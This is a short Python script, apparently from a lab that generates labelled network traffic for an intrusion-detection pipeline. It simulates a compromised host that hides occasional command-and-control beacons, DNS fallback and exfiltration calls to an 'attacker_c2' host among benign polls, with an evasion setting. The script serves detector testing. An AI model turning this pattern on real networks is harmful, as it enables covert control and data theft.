"""Compromised host (lab-only): the hard case. Does normal benign work (polls to the
target) AND low-rate C2 to the attacker, interleaved from one IP. Benign goes to the
target, malicious to the C2, so labelling stays unambiguous. Most flows in any window
are benign, so the window is malicious because of only a few flows: Tier-1 aggregates
are diluted, and Stage 2 must find the needle (the evidence flows)."""
import os
import socket
import time

from common import net
from roles import behaviors

C2_NAME = os.environ.get("C2_HOST", "attacker_c2")
TARGET_NAME = os.environ.get("TARGET_HOST", "target_env")
EVASION = os.environ.get("EVASION", "slow")
DURATION = int(os.environ.get("DURATION_S", "600"))


def _resolve(name: str, fallback: str) -> str:
    try:
        return socket.gethostbyname(name)
    except OSError:
        return fallback


C2_IP = _resolve(C2_NAME, os.environ.get("C2_DNS", "172.30.0.20"))
SELF_IP = os.environ.get("SELF_IP", "172.30.0.50")


def main() -> None:
    rng = net.seed_from_env()
    end = time.time() + DURATION
    since_beacon = 0.0
    base, jit = behaviors.beacon_interval(EVASION, rng)
    while time.time() < end:
        # Mostly benign work.
        for _ in range(rng.randint(2, 5)):
            behaviors.benign_poll(TARGET_NAME, rng)
            if rng.random() < 0.3:
                behaviors.benign_dns(os.environ.get("TARGET_DNS", "172.30.0.10"), rng)
            net.jittered_sleep(base_s=rng.choice([3, 5, 8]), jitter_frac=0.5)
            since_beacon += 6
        # Occasional low-rate C2, buried in the benign activity.
        if since_beacon >= base:
            if behaviors.beacon(C2_NAME, C2_IP, SELF_IP):
                behaviors.dns_fallback(C2_IP, SELF_IP, rng)
            if rng.random() < 0.25:
                behaviors.exfil(C2_NAME, C2_IP, SELF_IP, rng)
            since_beacon = 0.0


if __name__ == "__main__":
    main()
